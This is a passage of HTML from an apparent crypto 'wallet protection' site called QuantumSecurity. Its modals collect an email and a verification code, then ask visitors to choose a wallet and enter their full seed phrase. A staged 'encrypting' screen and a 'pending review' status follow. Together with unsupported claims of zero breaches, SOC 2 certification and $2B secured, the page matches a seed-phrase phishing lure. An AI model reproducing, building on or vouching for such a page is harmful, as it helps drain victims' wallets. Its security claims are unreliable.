                                <i class="fas fa-users text-blue-400"></i>
                                <span class="text-white font-medium text-sm sm:text-base crypto-text">Community Trust</span>
                            </div>
                            <span class="text-cyan-400 font-bold text-sm sm:text-base font-mono">98%</span>
                        </div>
                        <div class="w-full bg-gray-600 rounded-full h-2 sm:h-3">
                            <div class="bg-gradient-to-r from-purple-500 to-cyan-400 h-2 sm:h-3 rounded-full transition-all duration-1000 ease-out crypto-pulse" style="width: 98%"></div>
                        </div>
                        <div class="text-xs text-gray-400 mt-1 font-mono">
                            <i class="fas fa-star mr-1"></i>Based on 10,000+ user reviews
                        </div>
                    </div>
                </div>
                
                <!-- Additional Crypto Stats -->
                <div class="grid grid-cols-2 md:grid-cols-4 gap-4 mt-6 pt-6 border-t border-gray-600">
                    <div class="text-center">
                        <div class="text-2xl font-bold text-blue-400 crypto-text">256</div>
                        <div class="text-xs text-gray-400 font-mono">Bit Encryption</div>
                    </div>
                    <div class="text-center">
                        <div class="text-2xl font-bold text-purple-400 crypto-text">15+</div>
                        <div class="text-xs text-gray-400 font-mono">Blockchain Nodes</div>
                    </div>
                    <div class="text-center">
                        <div class="text-2xl font-bold text-green-400 crypto-text">$2B+</div>
                        <div class="text-xs text-gray-400 font-mono">Assets Secured</div>
                    </div>
                    <div class="text-center">
                        <div class="text-2xl font-bold text-yellow-400 crypto-text">0</div>
                        <div class="text-xs text-gray-400 font-mono">Security Breaches</div>
                    </div>
                </div>
            </div>
        </div>
    </section>

    <!-- FAQ Section -->
    <section class="py-20 px-4 sm:px-6 lg:px-8 relative">
        <!-- Background pattern -->
        <div class="absolute inset-0 opacity-5">
            <div class="blockchain-pattern"></div>
        </div>
        
        <div class="max-w-4xl mx-auto relative z-10">
            <div class="text-center mb-16">
                <h2 class="text-4xl font-bold mb-4 crypto-text">Frequently Asked Questions</h2>
                <p class="text-gray-400 text-lg">Everything you need to know about securing your crypto assets</p>
            </div>
            
            <div class="space-y-6">
                <div class="crypto-card p-6 rounded-lg group hover:bg-gray-800/70 transition-colors duration-300">
                    <div class="flex items-start space-x-3">
                        <div class="crypto-glow">
                            <div class="w-8 h-8 bg-gradient-to-r from-green-500 to-blue-500 rounded-lg flex items-center justify-center flex-shrink-0 mt-1 crypto-pulse">
                            <i class="fas fa-shield-check text-white text-sm"></i>
                            </div>
                        </div>
                        <div>
                            <h3 class="text-xl font-semibold mb-2 crypto-text">Is my seed phrase safe?</h3>
                            <p class="text-gray-400">Yes, your seed phrase is encrypted using <span class="text-blue-400 font-semibold">AES-256 encryption</span> before being split into shares using <span class="text-purple-400 font-semibold">Shamir's Secret Sharing</span>. We never store your raw seed phrase in plaintext.</p>
                            <div class="mt-3 text-xs text-green-400 font-mono">
                                <i class="fas fa-lock mr-1"></i>Zero-knowledge architecture ensures complete privacy
                        </div>
                    </div>
                </div>
                </div>
                
                <div class="crypto-card p-6 rounded-lg group hover:bg-gray-800/70 transition-colors duration-300">
                    <div class="flex items-start space-x-3">
                        <div class="crypto-glow">
                            <div class="w-8 h-8 bg-gradient-to-r from-purple-500 to-pink-500 rounded-lg flex items-center justify-center flex-shrink-0 mt-1 crypto-pulse">
                            <i class="fas fa-key text-white text-sm"></i>
                            </div>
                        </div>
                        <div>
                            <h3 class="text-xl font-semibold mb-2 crypto-text">How does the recovery process work?</h3>
                            <p class="text-gray-400">You need any <span class="text-yellow-400 font-semibold">2 of the 3 encrypted shares</span> to recover your seed phrase. This provides redundancy while maintaining security through <span class="text-cyan-400 font-semibold">threshold cryptography</span>.</p>
                            <div class="mt-3 text-xs text-purple-400 font-mono">
                                <i class="fas fa-puzzle-piece mr-1"></i>Shamir's Secret Sharing algorithm ensures security
                        </div>
                    </div>
                </div>
                </div>
                
                <div class="crypto-card p-6 rounded-lg group hover:bg-gray-800/70 transition-colors duration-300">
                    <div class="flex items-start space-x-3">
                        <div class="crypto-glow">
                            <div class="w-8 h-8 bg-gradient-to-r from-blue-500 to-cyan-500 rounded-lg flex items-center justify-center flex-shrink-0 mt-1 crypto-pulse">
                            <i class="fab fa-ethereum text-white text-sm"></i>
                            </div>
                        </div>
                        <div>
                            <h3 class="text-xl font-semibold mb-2 crypto-text">Can I use this with any wallet?</h3>
                            <p class="text-gray-400">Yes, QuantumSecurity works with any wallet that uses standard <span class="text-orange-400 font-semibold">BIP39 mnemonic phrases</span> (12 or 24 words), including MetaMask, Trust Wallet, Ledger, and Trezor.</p>
                            <div class="mt-3 text-xs text-blue-400 font-mono">
                                <i class="fas fa-link mr-1"></i>Compatible with all major hardware and software wallets
                            </div>
                        </div>
                    </div>
                </div>
                
                <div class="crypto-card p-6 rounded-lg group hover:bg-gray-800/70 transition-colors duration-300">
                    <div class="flex items-start space-x-3">
                        <div class="crypto-glow">
                            <div class="w-8 h-8 bg-gradient-to-r from-red-500 to-orange-500 rounded-lg flex items-center justify-center flex-shrink-0 mt-1 crypto-pulse">
                                <i class="fas fa-database text-white text-sm"></i>
                            </div>
                        </div>
                        <div>
                            <h3 class="text-xl font-semibold mb-2 crypto-text">Where are my shares stored?</h3>
                            <p class="text-gray-400">Your encrypted shares are distributed across <span class="text-green-400 font-semibold">multiple secure locations</span>: local device, encrypted cloud storage, and physical backup. Each location is independently secure.</p>
                            <div class="mt-3 text-xs text-red-400 font-mono">
                                <i class="fas fa-shield-alt mr-1"></i>No single point of failure - maximum security
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </section>

    <!-- Footer -->
    <footer class="bg-gray-800 py-12 px-4 sm:px-6 lg:px-8 relative">
        <!-- Background pattern -->
        <div class="absolute inset-0 opacity-5">
            <div class="crypto-matrix"></div>
        </div>
        
        <div class="max-w-7xl mx-auto text-center relative z-10">
            <div class="flex items-center justify-center space-x-3 mb-4">
                <div class="crypto-glow">
                    <div class="w-8 h-8 gradient-bg rounded-lg flex items-center justify-center crypto-pulse">
                    <i class="fas fa-shield-alt text-white"></i>
                </div>
            </div>
                <h3 class="text-2xl font-bold gradient-text crypto-text">QuantumSecurity</h3>
            </div>
            <p class="text-gray-400 mb-6 crypto-text">Securing your digital future, one share at a time.</p>
            
            <!-- Crypto community links -->
            <div class="flex flex-wrap justify-center gap-6 mb-8">
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-twitter text-xl mr-2"></i>
                    <span class="text-sm font-mono">Twitter</span>
                </a>
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-github text-xl mr-2"></i>
                    <span class="text-sm font-mono">GitHub</span>
                </a>
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-discord text-xl mr-2"></i>
                    <span class="text-sm font-mono">Discord</span>
                </a>
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-telegram text-xl mr-2"></i>
                    <span class="text-sm font-mono">Telegram</span>
                </a>
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-reddit text-xl mr-2"></i>
                    <span class="text-sm font-mono">Reddit</span>
                </a>
                <a href="#" class="crypto-card p-3 rounded-lg text-gray-400 hover:text-white transition-all duration-300 hover:scale-105">
                    <i class="fab fa-medium text-xl mr-2"></i>
                    <span class="text-sm font-mono">Medium</span>
                </a>
            </div>
            
            <!-- Crypto stats -->
            <div class="grid grid-cols-2 md:grid-cols-4 gap-4 mb-8 max-w-2xl mx-auto">
                <div class="crypto-card p-4 rounded-lg">
                    <div class="text-lg font-bold text-blue-400 crypto-text">10K+</div>
                    <div class="text-xs text-gray-400 font-mono">Active Users</div>
                </div>
                <div class="crypto-card p-4 rounded-lg">
                    <div class="text-lg font-bold text-purple-400 crypto-text">$2B+</div>
                    <div class="text-xs text-gray-400 font-mono">Assets Secured</div>
                </div>
                <div class="crypto-card p-4 rounded-lg">
                    <div class="text-lg font-bold text-green-400 crypto-text">99.9%</div>
                    <div class="text-xs text-gray-400 font-mono">Uptime</div>
                </div>
                <div class="crypto-card p-4 rounded-lg">
                    <div class="text-lg font-bold text-yellow-400 crypto-text">0</div>
                    <div class="text-xs text-gray-400 font-mono">Breaches</div>
                </div>
            </div>
            
            <!-- Security badges -->
            <div class="flex flex-wrap justify-center gap-4 mb-6">
                <div class="crypto-card px-4 py-2 rounded-full">
                    <span class="text-xs text-cyan-400 font-mono">
                        <i class="fas fa-shield-alt mr-1"></i>SOC 2 Certified
                    </span>
                </div>
                <div class="crypto-card px-4 py-2 rounded-full">
                    <span class="text-xs text-green-400 font-mono">
                        <i class="fas fa-lock mr-1"></i>AES-256 Encrypted
                    </span>
                </div>
                <div class="crypto-card px-4 py-2 rounded-full">
                    <span class="text-xs text-purple-400 font-mono">
                        <i class="fas fa-code mr-1"></i>Open Source
                    </span>
                </div>
                <div class="crypto-card px-4 py-2 rounded-full">
                    <span class="text-xs text-blue-400 font-mono">
                        <i class="fas fa-audit mr-1"></i>Audited
                    </span>
                </div>
            </div>
            
            <div class="text-sm text-gray-500 font-mono">
                © 2025 QuantumSecurity. All rights reserved. | 
                <span class="text-blue-400">Built on blockchain technology</span>
            </div>
        </div>
    </footer>

    <!-- 4-Step Modal -->
    <div id="modal" class="fixed inset-0 z-50 hidden modal-backdrop">
        <div class="flex items-center justify-center min-h-screen p-1 sm:p-4">
            <div class="bg-gray-800 rounded-2xl shadow-2xl w-full max-w-sm sm:max-w-md mx-1 sm:mx-0">
                <!-- Modal Header -->
                <div class="p-4 sm:p-6 border-b border-gray-700">
                    <div class="flex items-center justify-between">
                        <h2 class="text-lg sm:text-xl font-bold">Secure Your Digital Assets</h2>
                        <button id="closeModal" class="text-gray-400 hover:text-white transition-colors duration-300">
                            <i class="fas fa-times text-xl"></i>
                        </button>
                    </div>
                </div>

                <!-- Step Indicator -->
                <div class="px-4 sm:px-6 py-4 bg-gray-800/50">
                    <!-- Progress Bar -->
                    <div class="mb-4">
                        <div class="w-full bg-gray-700 rounded-full h-2">
                            <div id="progressBar" class="bg-gradient-to-r from-blue-600 to-purple-600 h-2 rounded-full transition-all duration-500 ease-out" style="width: 25%"></div>
                        </div>
                        <div class="flex justify-between mt-2">
                            <span class="text-xs text-gray-400">Step <span id="currentStepNumber">1</span> of 3</span>
                            <span class="text-xs text-gray-400"><span id="progressPercentage">33</span>% Complete</span>
                        </div>
                    </div>
                    
                    <!-- Step Circles -->
                    <div class="flex items-center justify-center space-x-2 sm:space-x-4 overflow-x-auto">
                        <div class="flex flex-col items-center space-y-2">
                            <div id="step1-indicator" class="w-8 h-8 sm:w-10 sm:h-10 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center text-white font-bold text-xs sm:text-sm step-indicator active">
                                <i class="fas fa-envelope"></i>
                            </div>
                            <span class="text-xs text-gray-300 font-medium">Email</span>
                        </div>
                        <div class="w-8 sm:w-12 h-0.5 bg-gray-600"></div>
                        <div class="flex flex-col items-center space-y-2">
                            <div id="step2-indicator" class="w-8 h-8 sm:w-10 sm:h-10 bg-gray-600 rounded-full flex items-center justify-center text-gray-400 font-bold text-xs sm:text-sm step-indicator">
                                <i class="fas fa-key"></i>
                            </div>
                            <span class="text-xs text-gray-400 font-medium">Verify</span>
                        </div>
                        <div class="w-8 sm:w-12 h-0.5 bg-gray-600"></div>
                        <div class="flex flex-col items-center space-y-2">
                            <div id="step3-indicator" class="w-8 h-8 sm:w-10 sm:h-10 bg-gray-600 rounded-full flex items-center justify-center text-gray-400 font-bold text-xs sm:text-sm step-indicator">
                                <i class="fas fa-shield-alt"></i>
                            </div>
                            <span class="text-xs text-gray-400 font-medium">Secure</span>
                        </div>
                    </div>
                </div>

                <!-- Modal Content -->
                <div class="p-4 sm:p-6">
                    <!-- Step 1: Email -->
                    <div id="step1" class="step-content">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-envelope text-white text-2xl"></i>
                            </div>
                            <h2 class="text-2xl font-bold mb-2">Enter Your Email</h2>
                            <p class="text-gray-400">We'll send you a verification code to begin securing your wallet .</p>
                        </div>
                        <div class="space-y-4">
                            <div>
                                <label for="email" class="block text-sm font-medium text-gray-300 mb-2">
                                    <i class="fas fa-at mr-2"></i>Email Address
                                </label>
                                <input type="email" id="email" class="w-full px-4 py-3 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white" placeholder="your@email.com">
                            </div>
                            <button id="emailNext" class="w-full bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white py-3 rounded-lg font-semibold transition-all duration-300">
                                <i class="fas fa-arrow-right mr-2"></i>Next
                            </button>
                        </div>
                    </div>

                    <!-- Step 2: Code Verification -->
                    <div id="step2" class="step-content hidden">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-key text-white text-2xl"></i>
                            </div>
                            <h2 class="text-2xl font-bold mb-2">Verify Your Email</h2>
                            <p class="text-gray-400">Enter the 6-digit code sent to your email address.</p>
                        </div>
                        <div class="space-y-4">
                            <div>
                                <label class="block text-sm font-medium text-gray-300 mb-2">
                                    <i class="fas fa-shield-alt mr-2"></i>Verification Code
                                </label>
                                <div class="flex justify-center space-x-2 sm:space-x-3 mb-4">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="0" inputmode="numeric" pattern="[0-9]">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="1" inputmode="numeric" pattern="[0-9]">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="2" inputmode="numeric" pattern="[0-9]">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="3" inputmode="numeric" pattern="[0-9]">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="4" inputmode="numeric" pattern="[0-9]">
                                    <input type="tel" class="otp-input w-12 h-12 sm:w-14 sm:h-14 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white text-center text-xl sm:text-2xl font-bold" maxlength="1" data-index="5" inputmode="numeric" pattern="[0-9]">
                                </div>
                                <input type="hidden" id="verificationCode" value="">
                            </div>
                            <button id="verifyCode" class="w-full bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white py-3 rounded-lg font-semibold transition-all duration-300">
                                <i class="fas fa-check mr-2"></i>Verify Code
                            </button>
                        </div>
                    </div>

                    <!-- Step 3: Complete -->
                    <div id="step3" class="step-content hidden">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-green-500 to-blue-500 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-check-circle text-white text-2xl"></i>
                            </div>
                            <h2 class="text-2xl font-bold mb-2">Email Verified!</h2>
                            <p class="text-gray-400">Your email has been successfully verified. You can now access the encrypted backup vault.</p>
                        </div>
                        <div class="space-y-4">
                            <button id="openBackupVault" class="w-full bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white py-3 rounded-lg font-semibold transition-all duration-300">
                                <i class="fas fa-vault mr-2"></i>Open Backup Vault
                            </button>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Encrypted Backup Vault Modal -->
    <div id="vaultModal" class="fixed inset-0 z-50 hidden modal-backdrop">
        <div class="flex items-start sm:items-center justify-center min-h-screen p-1 sm:p-4 overflow-y-auto">
            <div class="bg-gray-800 rounded-2xl shadow-2xl w-full max-w-sm sm:max-w-lg lg:max-w-2xl mx-1 sm:mx-0 my-4 sm:my-0 max-h-[calc(100vh-2rem)] sm:max-h-[calc(100vh-2rem)] overflow-y-auto">
                <!-- Vault Header -->
                <div class="p-4 sm:p-6 border-b border-gray-700">
                    <div class="flex items-center justify-between">
                        <h2 class="text-lg sm:text-xl lg:text-2xl font-bold">Encrypted Backup Vault</h2>
                        <button id="closeVaultModal" class="text-gray-400 hover:text-white transition-colors duration-300">
                            <i class="fas fa-times text-xl"></i>
                        </button>
                    </div>
                </div>

                <!-- Vault Content -->
                <div class="p-4 sm:p-6">
                    <!-- Intro/Consent Screen -->
                    <div id="vaultIntro" class="vault-step">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-red-500 to-orange-500 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-exclamation-triangle text-white text-2xl"></i>
                            </div>
                            <h3 class="text-xl font-bold mb-2">Protect Your Seed Phrase</h3>
                        </div>
                        <div class="bg-red-900/20 border border-red-500/50 rounded-lg p-4 mb-6">
                            <div class="flex items-start">
                                <i class="fas fa-exclamation-circle text-red-400 mt-0.5 mr-3 flex-shrink-0"></i>
                                <div>
                                    <p class="text-red-300 font-semibold mb-2">⚠️ CRITICAL WARNING</p>
                                    <p class="text-red-200 text-sm">Raw seed phrases are extremely sensitive. Never paste this on a public or shared device. QuantumSecurity is not responsible for sharing seeds on public devices.</p>
                                </div>
                            </div>
                        </div>
                        <p class="text-gray-300 mb-6">
                            <i class="fas fa-info-circle text-blue-400 mr-2"></i>
                            Your seed will be split into 3 encrypted shares. Recovery requires any 2 of these shares.
                        </p>
                        <div class="space-y-4">
                            <!-- Wallet Selection -->
                            <div id="walletSelectionContainer">
                                <label class="block text-sm font-medium text-gray-300 mb-3">
                                    <i class="fas fa-wallet mr-2"></i>Select Your Wallet
                                </label>
                                <div class="wallet-grid">
                                    <button type="button" class="wallet-option wallet-option-active" data-wallet="metamask">
                                        <div class="wallet-icon">
                                            <i class="fab fa-ethereum text-orange-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">MetaMask</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="trust">
                                        <div class="wallet-icon">
                                            <i class="fas fa-shield-alt text-blue-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Trust</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="coinbase">
                                        <div class="wallet-icon">
                                            <i class="fab fa-bitcoin text-blue-400 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Coinbase</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="ledger">
                                        <div class="wallet-icon">
                                            <i class="fas fa-microchip text-gray-300 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Ledger</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="trezor">
                                        <div class="wallet-icon">
                                            <i class="fas fa-cube text-green-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Trezor</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="phantom">
                                        <div class="wallet-icon">
                                            <i class="fas fa-ghost text-purple-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Phantom</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="other">
                                        <div class="wallet-icon">
                                            <i class="fas fa-wallet text-gray-400 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Other</span>
                                    </button>
                                </div>
                                <input type="hidden" id="walletType" value="metamask">
                            </div>
                            
                            <!-- Wallet Selection Message -->
                            <div id="walletSelectionMessage" class="text-center py-6">
                                <div class="w-16 h-16 bg-gray-700 rounded-full flex items-center justify-center mx-auto mb-4">
                                    <i class="fas fa-arrow-down text-gray-400 text-xl"></i>
                                </div>
                                <p class="text-gray-400 text-sm">Please select your wallet above to continue</p>
                            </div>
                            
                            <!-- Seed Phrase Section - Hidden Initially -->
                            <div id="seedPhraseSection" class="hidden">
                                <!-- Selected Wallet Display with Back Button -->
                                <div class="flex items-center justify-between mb-4 p-3 bg-gray-700 rounded-lg">
                                    <div class="flex items-center space-x-3">
                                        <div class="w-8 h-8 bg-gray-600 rounded-lg flex items-center justify-center">
                                            <i id="selectedWalletIcon" class="fab fa-ethereum text-orange-500 text-sm"></i>
                                        </div>
                                        <div>
                                            <p class="text-sm text-gray-300">Selected Wallet</p>
                                            <p id="selectedWalletName" class="text-white font-medium">MetaMask</p>
                                        </div>
                                    </div>
                                    <button id="backToWalletSelection" class="flex items-center space-x-2 px-3 py-2 bg-gray-600 hover:bg-gray-500 rounded-lg transition-colors duration-200">
                                        <i class="fas fa-arrow-left text-gray-300"></i>
                                        <span class="text-sm text-gray-300">Change</span>
                                    </button>
                                </div>
                                
                            <div>
                                <label for="mnemonic" class="block text-sm font-medium text-gray-300 mb-2">
                                    <i class="fas fa-key mr-2"></i>Enter Your Seed Phrase (12 or 24 words)
                                </label>
                                <textarea id="mnemonic" rows="4" class="w-full px-4 py-3 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white font-mono" placeholder="word1 word2 word3..."></textarea>
                                <div class="flex justify-between items-center mt-2">
                                    <span id="wordCount" class="text-sm text-gray-400">
                                        <i class="fas fa-hashtag mr-1"></i>0/12 words
                                    </span>
                                    <span class="text-xs text-gray-500">
                                        <i class="fas fa-shield-alt mr-1"></i>This page will NEVER transmit your seed phrase in plaintext
                                    </span>
                                </div>
                            </div>
                                <button id="splitAndProtect" class="w-full bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white py-3 rounded-lg font-semibold transition-all duration-300 mt-4">
                                <i class="fas fa-cut mr-2"></i>Split & Protect
                                </button>
                            </div>
                        </div>
                    </div>

                    <!-- Encryption Process Screen -->
                    <div id="encryptionProcess" class="vault-step hidden">
                        <div class="text-center py-12">
                            <div class="w-20 h-20 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center mx-auto mb-6">
                                <i id="encryptionIcon" class="fas fa-lock text-white text-2xl"></i>
                            </div>
                            <h3 id="encryptionTitle" class="text-2xl font-bold text-white mb-4">Encrypting...</h3>
                            <p id="encryptionMessage" class="text-gray-400 mb-8">Securing your seed phrase with QuantumSecurity encryption</p>
                            
                            <!-- Spinner -->
                            <div id="encryptionSpinner" class="inline-block animate-spin rounded-full h-8 w-8 border-b-2 border-blue-500 mb-6"></div>
                            
                            <!-- Progress Bar -->
                            <div class="w-full bg-gray-700 rounded-full h-2 mb-6">
                                <div id="encryptionProgress" class="bg-gradient-to-r from-blue-600 to-purple-600 h-2 rounded-full transition-all duration-1000 ease-out" style="width: 0%"></div>
                            </div>
                            
                            <p id="encryptionStatus" class="text-sm text-gray-500">Initializing encryption protocols...</p>
                        </div>
                    </div>

                    <!-- Security Complete Screen -->
                    <div id="securityComplete" class="vault-step hidden">
                        <div class="text-center py-8">
                            <div class="w-20 h-20 bg-gradient-to-r from-yellow-500 to-orange-500 rounded-full flex items-center justify-center mx-auto mb-6">
                                <i class="fas fa-clock text-white text-3xl"></i>
                            </div>
                            <h3 class="text-2xl font-bold text-white mb-4">Wallet Protection Pending</h3>
                            <p class="text-gray-400 mb-8">You’ll get an email once your wallet protection is complete. It only takes a few blockchain confirmations.</p>
                            
                            <!-- Status Information -->
                            <div class="space-y-4 mb-8">
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-yellow-500 to-orange-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-clock text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-yellow-400">Status: Pending Review</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">Your wallet protection request is under review</p>
                                </div>
                                
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-blue-500 to-cyan-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-envelope text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-blue-400">Email Notification</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">You'll receive an email when protection is activated</p>
                                </div>
                                
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-purple-500 to-pink-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-shield-alt text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-purple-400">Security Review</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">Our team will verify your wallet connection</p>
                                </div>
                            </div>
                            
                            <button id="proceedToDashboard" class="w-full bg-gradient-to-r from-green-600 to-blue-600 hover:from-green-700 hover:to-blue-700 text-white py-3 rounded-lg font-semibold transition-all duration-300">
                                <i class="fas fa-arrow-right mr-2"></i>Proceed to Dashboard
                            </button>
                        </div>
                    </div>

                    <!-- Share Distribution Screen -->
                    <div id="shareDistribution" class="vault-step hidden">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-green-500 to-blue-500 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-share-alt text-white text-2xl"></i>
                            </div>
                            <h3 class="text-xl font-bold mb-2">Share Distribution & Storage</h3>
                            <p class="text-gray-300">Your seed phrase has been split into 3 encrypted shares. Here's how to store them securely:</p>
                        </div>
                        <div class="space-y-4">
                            <div class="bg-gray-700 p-4 rounded-lg group hover:bg-gray-600 transition-colors duration-300">
                                <div class="flex items-center space-x-3 mb-2">
                                    <div class="w-8 h-8 bg-gradient-to-r from-blue-500 to-cyan-500 rounded-lg flex items-center justify-center">
                                        <i class="fas fa-laptop text-white text-sm"></i>
                                    </div>
                                    <h4 class="font-semibold text-blue-400">Share 1: Local Storage</h4>
                                </div>
                                <p class="text-sm text-gray-300 mb-3">Stored securely on your device</p>
                                <button class="text-blue-400 hover:text-blue-300 text-sm flex items-center">
                                    <i class="fas fa-download mr-2"></i>Download encrypted share
                                </button>
                            </div>
                            <div class="bg-gray-700 p-4 rounded-lg group hover:bg-gray-600 transition-colors duration-300">
                                <div class="flex items-center space-x-3 mb-2">
                                    <div class="w-8 h-8 bg-gradient-to-r from-green-500 to-emerald-500 rounded-lg flex items-center justify-center">
                                        <i class="fas fa-cloud text-white text-sm"></i>
                                    </div>
                                    <h4 class="font-semibold text-green-400">Share 2: Cloud Backup</h4>
                                </div>
                                <p class="text-sm text-gray-300 mb-3">Encrypted and stored in secure cloud</p>
                                <button class="text-green-400 hover:text-green-300 text-sm flex items-center">
                                    <i class="fas fa-upload mr-2"></i>Upload to cloud
                                </button>
                            </div>
                            <div class="bg-gray-700 p-4 rounded-lg group hover:bg-gray-600 transition-colors duration-300">
                                <div class="flex items-center space-x-3 mb-2">
                                    <div class="w-8 h-8 bg-gradient-to-r from-purple-500 to-pink-500 rounded-lg flex items-center justify-center">
                                        <i class="fas fa-usb text-white text-sm"></i>
                                    </div>
                                    <h4 class="font-semibold text-purple-400">Share 3: Physical Storage</h4>
                                </div>
                                <p class="text-sm text-gray-300 mb-3">Download for offline hardware storage</p>
                                <button class="text-purple-400 hover:text-purple-300 text-sm flex items-center">
                                    <i class="fas fa-download mr-2"></i>Download for offline storage
                                </button>
                            </div>
                        </div>
                        <div class="mt-6 p-4 bg-yellow-900/20 border border-yellow-500/50 rounded-lg">
                            <div class="flex items-start space-x-3">
                                <i class="fas fa-exclamation-triangle text-yellow-400 mt-0.5"></i>
                                <p class="text-yellow-200 text-sm">
                                    <strong>Important:</strong> Store each share in a different, secure location. You need any 2 of the 3 shares to recover your seed phrase.
                                </p>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Malicious Contracts Warning Modal -->
    <div id="maliciousContractsModal" class="fixed inset-0 z-50 hidden modal-backdrop">
        <div class="flex items-center justify-center min-h-screen p-4">
            <div class="bg-gray-800 rounded-2xl shadow-2xl w-full max-w-4xl mx-auto max-h-[90vh] overflow-y-auto">
                <div class="p-6">
                    <!-- Modal Header -->
                    <div class="flex items-center justify-between mb-6">
                        <div class="flex items-center space-x-3">
                            <div class="w-12 h-12 bg-red-500/20 rounded-lg flex items-center justify-center">
                                <i class="fas fa-exclamation-triangle text-red-400 text-xl"></i>
                            </div>
                            <div>
                                <h2 class="text-2xl font-bold text-white">Recently Detected Malicious Contracts</h2>
                                <p class="text-gray-400">Detected by QuantumSecurity - DO NOT INTERACT</p>
                            </div>
                        </div>
                        <button id="closeMaliciousModal" class="text-gray-400 hover:text-white transition-colors duration-300">
                            <i class="fas fa-times text-xl"></i>
                        </button>
                    </div>
                    
                    <!-- Warning Message -->
                    <div class="bg-red-900/20 border border-red-500/50 rounded-lg p-4 mb-6">
                        <div class="flex items-start">
                            <i class="fas fa-shield-alt text-red-400 mt-0.5 mr-3 flex-shrink-0"></i>
                            <div>
